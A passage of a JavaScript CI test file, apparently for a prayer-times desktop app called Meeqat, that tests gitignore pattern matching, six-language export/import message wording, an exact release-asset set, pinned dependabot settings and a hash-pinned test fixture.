      'dropping ' + pattern + ' must fail');
  }
  assert.ok(gitignoreProblems12(clean + '*.md\n', ['README.md'])
    .some((p) => p.includes('swallows')),
    'a pattern swallowing a real file must fail');
  assert.ok(gitignoreMatch('*.env', 'a/b/prod.env'),
    'slashless pattern matches at any depth');
  assert.ok(!gitignoreMatch('*.env', 'prod.env.txt'),
    '*.env does not match a longer suffix');
  assert.ok(gitignoreMatch('release-assets/', 'release-assets/x.exe'),
    'directory pattern matches under it');
  // Round-13 character classes: understood, not literal.
  assert.ok(gitignoreMatch('*.ke[y]', 'a/b/updater.key'),
    'single-member class matches');
  assert.ok(!gitignoreMatch('*.ke[y]', 'a/b/updater.kez'),
    'single-member class rejects other letters');
  assert.ok(gitignoreMatch('*.[kp]em', 'cert.pem'),
    'class alternatives match');
  assert.ok(!gitignoreMatch('*.[kp]em', 'cert.xem'),
    'class alternatives reject outsiders');
  assert.ok(gitignoreMatch('[a-c]*.env', 'app.env'),
    'range class matches inside the range');
  assert.ok(!gitignoreMatch('[a-c]*.env', 'prod.env'),
    'range class rejects outside the range');
  assert.ok(gitignoreMatch('[!a]*.env', 'prod.env'),
    'negated class matches');
  assert.ok(!gitignoreMatch('[!a]*.env', 'app.env'),
    'negated class rejects its member');
  assert.ok(gitignoreMatch('[]a]*.env', '].env'),
    'leading ] is a literal class member');
  assert.ok(!gitignoreMatch('[]a]*.env', 'b.env'),
    'leading-] class rejects outsiders');
  assert.ok(gitignoreMatch('*.ke\\[y\\]', 'a.ke[y]'),
    'escaped brackets stay literal');
  assert.ok(!gitignoreMatch('*.ke\\[y\\]', 'a.key'),
    'escaped brackets do not form a class');
  // Malformed/unsupported spellings are refused explicitly.
  assert.throws(() => gitignoreMatch('*.ke[y', 'a.key'),
    /character class/,
    'unterminated class must throw');
  assert.ok(gitignoreProblems12(clean + '*.ke[y\n', [])
    .some((p) => p.includes('unsupported')),
    'unterminated class in .gitignore must fail the gate');
  assert.ok(gitignoreProblems12(
    clean + '*.[[:alpha:]]env\n', [])
    .some((p) => p.includes('unsupported')),
    'POSIX class in .gitignore must fail the gate');
  assert.ok(gitignoreProblems12(clean + '*.m[d]\n',
    ['README.md']).some((p) => p.includes('swallows')),
    'a class pattern swallowing a real file must fail');
});

// ------------------------------------------------------------------
// بسائط CI: backup-message direction in all six languages
// ------------------------------------------------------------------

// Round 11 checked direction wording for ar/en only; the
// ur/id/tr/fr texts could cross export/import (or call an
// export failure an invalid file) unseen. Every language
// now: the export fallback must actually say export, must
// not say import, and must not say invalid; the import
// fallback must say import and must not say export.
const DIRECTION_WORDING = {
  ar: {
    invalid: /غير صالح/, import: /استيراد|أستورد|استورد/,
    export: /تصدير|أصدّر|صدّر/
  },
  en: {
    invalid: /invalid/i, import: /import/i, export: /export/i
  },
  ur: { invalid: /غلط/, import: /درآمد/, export: /برآمد/ },
  id: {
    invalid: /tidak valid/i, import: /impor/i, export: /ekspor/i
  },
  tr: {
    invalid: /geçersiz/i, import: /içe aktar/i,
    export: /dışa aktar/i
  },
  fr: {
    invalid: /invalide/i, import: /import/i, export: /export/i
  }
};

function backupDirectionProblems12(exportKey, importKey, strings) {
  const problems = [];
  for (const lang of Object.keys(DIRECTION_WORDING)) {
    const table = strings && strings[lang];
    if (!table) {
      problems.push(lang + ' strings missing entirely');
      continue;
    }
    const wording = DIRECTION_WORDING[lang];
    const exportText = table[exportKey];
    const importText = table[importKey];
    if (typeof exportText !== 'string' || exportText === '' ||
        typeof importText !== 'string' || importText === '') {
      problems.push(lang + ' export/import fallback text ' +
        'missing or empty');
      continue;
    }
    if (!wording.export.test(exportText)) {
      problems.push(lang + ' export fallback does not say ' +
        'export: ' + JSON.stringify(exportText));
    }
    if (wording.import.test(exportText)) {
      problems.push(lang + ' export fallback mentions ' +
        'import: ' + JSON.stringify(exportText));
    }
    if (wording.invalid.test(exportText)) {
      problems.push(lang + ' export fallback calls the ' +
        'backup file invalid: ' + JSON.stringify(exportText));
    }
    if (!wording.import.test(importText)) {
      problems.push(lang + ' import fallback does not say ' +
        'import: ' + JSON.stringify(importText));
    }
    if (wording.export.test(importText)) {
      problems.push(lang + ' import fallback mentions ' +
        'export: ' + JSON.stringify(importText));
    }
  }
  return problems;
}

function fallbackKeyAfter(source, invokeName) {
  const at = source.indexOf("invoke('" + invokeName + "')");
  if (at < 0) return null;
  const m = source.slice(at)
    .match(/rustErrorMessage\(err,\s*'([A-Za-z]+)'\)/);
  return m ? m[1] : null;
}

test('backup fallbacks name their direction in 6 languages (بسائط CI)', () => {
  const settingsApp = read('src/settings-app.js');
  const { STRINGS } = require('../src/i18n.js');
  const exportKey = fallbackKeyAfter(settingsApp, 'export_settings');
  const importKey = fallbackKeyAfter(settingsApp, 'import_settings');
  assert.ok(exportKey && importKey,
    'fallback keys not found in settings-app.js');
  assert.deepEqual(
    backupDirectionProblems12(exportKey, importKey, STRINGS), [],
    'export/import fallback direction drifted in some language');
});

test('backup direction gate catches crossed texts x6 (synthetic)', () => {
  const { STRINGS } = require('../src/i18n.js');
  assert.deepEqual(backupDirectionProblems12(
    'exportFailed', 'importFailed', STRINGS), [],
    'real texts must pass');
  for (const lang of Object.keys(DIRECTION_WORDING)) {
    const crossed = structuredClone(STRINGS);
    const tmp = crossed[lang].exportFailed;
    crossed[lang].exportFailed = crossed[lang].importFailed;
    crossed[lang].importFailed = tmp;
    assert.ok(backupDirectionProblems12(
      'exportFailed', 'importFailed', crossed)
      .some((p) => p.startsWith(lang + ' ')),
      'crossed ' + lang + ' texts must fail');
    const invalid = structuredClone(STRINGS);
    invalid[lang].exportFailed = invalid[lang].backupFailed;
    assert.ok(backupDirectionProblems12(
      'exportFailed', 'importFailed', invalid)
      .some((p) => p.startsWith(lang + ' ')),
      'invalid-file export text in ' + lang + ' must fail');
  }
});

// ------------------------------------------------------------------
// بسائط CI: release-assets exact set after collect
// ------------------------------------------------------------------

// A stray file entering release-assets after collect would
// be checksummed and shipped in the draft. The collect /
// sign / latest.json / SHA256SUMS / publish scripts are
// pinned literally by the whole-step gate above; this
// models the resulting set so the expected shape is stated
// and mutation-tested: exactly the five collected assets,
// the three updater signatures, latest.json, SHA256SUMS.
const RELEASE_ASSET_KINDS = [
  [/\.exe$/, 'Windows NSIS installer'],
  [/\.AppImage$/, 'Linux AppImage'],
  [/\.deb$/, 'Linux deb'],
  [/\.dmg$/, 'macOS DMG'],
  [/\.app\.tar\.gz$/, 'macOS updater archive']
];

function releaseAssetProblems(names) {
  const problems = [];
  const sorted = [...names].sort();
  if (new Set(sorted).size !== sorted.length) {
    problems.push('duplicate release asset names: ' +
      sorted.join(', '));
  }
  for (const [re, label] of RELEASE_ASSET_KINDS) {
    const matches = sorted.filter((n) => re.test(n) &&
      !n.endsWith('.sig'));
    if (matches.length !== 1) {
      problems.push('expected exactly one ' + label +
        ', found ' + matches.length + ': ' +
        (matches.join(', ') || 'none'));
    }
  }
  const sigs = sorted.filter((n) => n.endsWith('.sig'));
  if (sigs.length !== 3) {
    problems.push('expected exactly 3 .sig files, found ' +
      sigs.length);
  }
  for (const sig of sigs) {
    if (!sorted.includes(sig.slice(0, -4))) {
      problems.push('signature without its asset: ' + sig);
    }
  }
  for (const required of ['latest.json', 'SHA256SUMS']) {
    if (!sorted.includes(required)) {
      problems.push('release set is missing ' + required);
    }
  }
  const accounted = sorted.filter((n) =>
    n === 'latest.json' || n === 'SHA256SUMS' ||
    n.endsWith('.sig') ||
    RELEASE_ASSET_KINDS.some(([re]) => re.test(n)));
  if (accounted.length !== sorted.length) {
    const extra = sorted.filter((n) => !accounted.includes(n));
    problems.push('unaccounted extra file(s) would ship ' +
      'in the draft: ' + extra.join(', '));
  }
  if (sorted.length !== 10) {
    problems.push('release set must be exactly 10 files ' +
      '(5 assets + 3 sig + latest.json + SHA256SUMS), ' +
      'found ' + sorted.length);
  }
  return problems;
}

test('release-assets set model exact; collect script pinned (بسائط CI)', () => {
  // The collect step is pinned literally by the step gate;
  // state its five collect lines explicitly so a reader
  // sees the contract without diffing the whole step.
  const collect = EXPECTED_BUILD_STEPS.sign.find((s) =>
    s.run && s.run.includes('collect()'));
  assert.ok(collect, 'collect step missing from pinned steps');
  const collectLines = collect.run.split('\n')
    .filter((l) => l.trimStart().startsWith("collect '"));
  assert.deepEqual(collectLines.map((l) => l.trim()), [
    "collect 'dist/windows/*.exe' 'Windows NSIS installer'",
    "collect 'dist/linux/appimage/*.AppImage' 'Linux AppImage'",
    "collect 'dist/linux/deb/*.deb' 'Linux deb'",
    "collect 'dist/macos/dmg/*.dmg' 'macOS DMG'",
    "collect 'dist/macos/macos/*.app.tar.gz' 'macOS updater archive'"
  ], 'collect must gather exactly the five reviewed assets');
});

test('release set gate catches extra/missing files (synthetic)', () => {
  const clean = [
    'Meeqat_0.1.0_x64-setup.exe', 'Meeqat_0.1.0_x64-setup.exe.sig',
    'Meeqat_0.1.0_amd64.AppImage', 'Meeqat_0.1.0_amd64.AppImage.sig',
    'Meeqat_0.1.0_amd64.deb', 'Meeqat_0.1.0_aarch64.dmg',
    'Meeqat.app.tar.gz', 'Meeqat.app.tar.gz.sig',
    'latest.json', 'SHA256SUMS'
  ];
  assert.deepEqual(releaseAssetProblems(clean), [],
    'reviewed set must pass');
  for (const bad of [
    [...clean, 'stray.dll'],
    [...clean, 'notes.txt'],
    clean.filter((n) => n !== 'latest.json'),
    clean.filter((n) => n !== 'SHA256SUMS'),
    [...clean, 'second.deb'],
    clean.filter((n) => !n.endsWith('.deb')),
    [...clean, 'orphan.exe.sig'],
    [...clean, clean[0]]
  ]) {
    assert.ok(releaseAssetProblems(bad).length > 0,
      'release set must fail for: ' + bad.join(', '));
  }
});

// ------------------------------------------------------------------
// بسائط CI: dependabot canonical + fixtures content
// ------------------------------------------------------------------

// Same exact structure as round 11, compared canonically:
// reordering keys in dependabot.yml (same meaning) no
// longer fails, while ignore/limit/cooldown/group changes
// still do. (The round-11 gate remains order-sensitive
// until the coordinator retires it; this is its successor.)
function dependabotProblems12(dep) {
  if (canonical(dep) === canonical(EXPECTED_DEPENDABOT)) return [];
  return ['dependabot.yml must be exactly ' +
    canonical(EXPECTED_DEPENDABOT) + ', found ' +
    canonical(dep) + ' — ignore/limit/cooldown/group ' +
    'changes can stop or widen updates silently'];
}

test('dependabot pinned canonically, key order free (بسائط CI)', () => {
  assert.deepEqual(dependabotProblems12(dependabot), [],
    'dependabot.yml drifted from the reviewed structure');
});

test('dependabot gate: reorder passes, stoppers fail (synthetic)', () => {
  const reordered = JSON.parse(JSON.stringify(dependabot,
    Object.keys(dependabot).sort().reverse()));
  // Deep reorder: rebuild every object with reversed keys.
  const flip = (v) => Array.isArray(v) ? v.map(flip)
    : v && typeof v === 'object'
      ? Object.fromEntries(Object.entries(v).reverse()
          .map(([k, val]) => [k, flip(val)]))
      : v;
  assert.deepEqual(dependabotProblems12(flip(dependabot)), [],
    'key reordering alone must not false-positive');
  assert.ok(reordered, 'reorder helper sanity');
  const mutations = [
    ['ignore everything', (d) => {
      d.updates[0].ignore = [{ 'dependency-name': '*' }];
    }],
    ['PR limit zero', (d) => {
      d.updates[1]['open-pull-requests-limit'] = 0;
    }],
    ['cooldown dropped', (d) => { delete d.updates[2].cooldown; }],
    ['group widened to major', (d) => {
      d.updates[1].groups['minor-and-patch']['update-types']
        .push('major');
    }],
    ['insecure external code execution', (d) => {
      d.updates[0]['insecure-external-code-execution'] = 'allow';
    }]
  ];
  for (const [label, mutate] of mutations) {
    const dep = structuredClone(dependabot);
    mutate(dep);
    assert.ok(dependabotProblems12(dep).length > 0,
      label + ' must fail the gate');
  }
});

// Fixture content was unpinned: editing an expected prayer
// time in fixtures-aladhan.json would move the goalposts
// the calc tests check against, green.
function fixtureProblems(bytes) {
  const problems = [];
  if (bytes.length !== EXPECTED_FIXTURE_BYTES) {
    problems.push('fixtures-aladhan.json must be exactly ' +
      EXPECTED_FIXTURE_BYTES + ' bytes, found ' + bytes.length);
  }
  const hash = crypto.createHash('sha256').update(bytes)
    .digest('hex');
  if (hash !== EXPECTED_FIXTURE_SHA256) {
    problems.push('fixtures-aladhan.json sha256 must be ' +
      EXPECTED_FIXTURE_SHA256 + ', found ' + hash +
      ' — fixture edits move the goalposts; review here');
  }
  return problems;
}

test('aladhan fixture content pinned by hash (بسائط CI)', () => {
  assert.deepEqual(fixtureProblems(
    fs.readFileSync(path.join(root, 'tests/fixtures-aladhan.json'))),
    [], 'fixture drifted from the reviewed content');
});

test('fixture gate catches goalpost edits (synthetic)', () => {
  const real = fs.readFileSync(
    path.join(root, 'tests/fixtures-aladhan.json'));
  assert.deepEqual(fixtureProblems(real), [],
    'real fixture must pass');
  const tweaked = Buffer.from(real);
  tweaked[tweaked.length - 2] ^= 1;
  assert.ok(fixtureProblems(tweaked).length > 0,
    'one-byte fixture edit must fail');
  assert.ok(fixtureProblems(Buffer.from('{}')).length > 0,
    'replaced fixture must fail');
});
